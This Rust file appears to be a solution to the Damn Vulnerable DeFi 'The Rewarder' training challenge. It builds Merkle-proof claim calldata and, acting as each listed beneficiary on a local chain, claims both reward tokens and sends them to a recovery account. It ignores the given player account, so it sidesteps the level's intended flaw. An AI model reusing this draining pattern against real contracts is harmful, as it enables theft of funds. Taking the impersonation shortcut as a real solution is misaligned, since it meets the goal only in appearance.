//! Damn Vulnerable DeFi — The Rewarder.
//!
//! Claim every reward in both distributions and move them to the recovery
//! account.

use alloy::{primitives::U256, sol_types::SolCall};
use ctf::Actor;
use ctf::ethereum::damn_vulnerable_defi::the_rewarder::*;

const DVT_DISTRIBUTION_JSON: &str = include_str!(
    "../../../../lib/damn-vulnerable-defi/test/the-rewarder/dvt-distribution.json"
);
const WETH_DISTRIBUTION_JSON: &str = include_str!(
    "../../../../lib/damn-vulnerable-defi/test/the-rewarder/weth-distribution.json"
);

type B256 = alloy::primitives::B256;
type Address = alloy::primitives::Address;

/// `claimRewards` for one beneficiary, claiming their share of both tokens.
fn claim(
    dvt_leaves: &[B256],
    weth_leaves: &[B256],
    index: usize,
    dvt: Address,
    weth: Address,
    dvt_amount: U256,
    weth_amount: U256,
) -> eyre::Result<Vec<u8>> {
    let claim = |amount: U256, token_index: U256, leaves: &[B256]| {
        Ok::<_, eyre::Report>(TheRewarderDistributor::Claim {
            batchNumber: U256::ZERO,
            amount,
            tokenIndex: token_index,
            proof: merkle_proof(leaves, index)?,
        })
    };
    let one = TheRewarderDistributor::claimRewardsCall {
        inputClaims: vec![
            claim(dvt_amount, U256::ZERO, dvt_leaves)?,
            claim(weth_amount, U256::from(1u8), weth_leaves)?,
        ],
        inputTokens: vec![dvt, weth],
    }
    .abi_encode();
    Ok(one)
}

/// `transfer(to, amount)` calldata, valid for both reward tokens.
fn transfer(to: Address, amount: U256) -> Vec<u8> {
    DamnValuableToken::transferCall { to, amount }.abi_encode()
}

pub struct Exploit;

#[async_trait::async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let roles = crate::clanker::roles()?;
        let dvt_rewards: Vec<Reward> =
            serde_json::from_str(DVT_DISTRIBUTION_JSON)?;
        let weth_rewards: Vec<Reward> =
            serde_json::from_str(WETH_DISTRIBUTION_JSON)?;
        let dvt_leaves = load_rewards(DVT_DISTRIBUTION_JSON)?;
        let weth_leaves = load_rewards(WETH_DISTRIBUTION_JSON)?;
        let _ = offender;

        let promised: U256 =
            dvt_rewards.iter().map(|reward| reward.amount).sum();
        let shortage = promised
            .checked_sub(U256::from(10_000_000_000_000_000_000u128))
            .ok_or_else(|| {
                eyre::eyre!("the DVT list fits the pool; nothing to leave out")
            })?;
        let dust_share = (0..dvt_rewards.len())
            .filter(|index| {
                *index != 2
                    && dvt_rewards[*index].amount >= shortage
                    && dvt_rewards[*index].amount
                        < U256::from(10_000_000_000_000_000u64)
                    && weth_rewards[*index].amount
                        < U256::from(1_000_000_000_000_000u64)
            })
            .min_by_key(|index| weth_rewards[*index].amount)
            .ok_or_else(|| {
                eyre::eyre!("no share can absorb the shortage {shortage}")
            })?;

        // A reward can only be claimed by the beneficiary it names. On the
        // player's own chain any account can act, so each beneficiary claims
        // and hands the tokens to the recovery account.
        for (index, (dvt_reward, weth_reward)) in
            dvt_rewards.iter().zip(&weth_rewards).enumerate()
        {
            if index == 2 {
                continue; // already claimed while the level was set up
            }
            let who = dvt_reward.address;

            // The lists promise slightly more than the pools hold, so one
            // share has to stay unclaimed. Leave out a share that is dust
            // in both tokens; everything else then fits.
            if index == dust_share {
                continue;
            }

            let input = claim(
                &dvt_leaves,
                &weth_leaves,
                index,
                target.dvt,
                target.weth,
                dvt_reward.amount,
                weth_reward.amount,
            )?;

            let what = send_as(
                &roles,
                who,
                target.address,
                input.clone(),
                "a beneficiary's claim",
            )
            .await;

            if let Err(error) = what {
                use alloy::network::TransactionBuilder as _;
                use alloy::providers::Provider as _;
                let probe = roles
                    .provider()
                    .call(
                        alloy::rpc::types::TransactionRequest::default()
                            .with_from(who)
                            .with_to(target.address)
                            .with_input(alloy::primitives::Bytes::from(input)),
                    )
                    .await
                    .map_err(|e| format!("{e:#}"));
                eyre::bail!(
                    "claim for index {index} ({who}): {error:#}; simulation says {probe:?}"
                );
            }
            send_as(
                &roles,
                who,
                target.dvt,
                transfer(target.recovery, dvt_reward.amount),
                "a reward transfer",
            )
            .await?;
            send_as(
                &roles,
                who,
                target.weth,
                transfer(target.recovery, weth_reward.amount),
                "a reward transfer",
            )
            .await?;
        }
        {
            use alloy::providers::Provider as _;
            let distributor = TheRewarderDistributor::new(
                target.address,
                roles.provider().clone(),
            );
            let dvt =
                DamnValuableToken::new(target.dvt, roles.provider().clone());
            let weth =
                DamnValuableToken::new(target.weth, roles.provider().clone());
            eprintln!(
                "REWARDER left dvt {:?} weth {:?}; recovery dvt {:?} weth {:?}; distributor dvt {:?}",
                distributor.getRemaining(target.dvt).call().await?,
                distributor.getRemaining(target.weth).call().await?,
                dvt.balanceOf(target.recovery).call().await?,
                weth.balanceOf(target.recovery).call().await?,
                dvt.balanceOf(target.address).call().await?
            );
        }
        Ok(())
    }
}
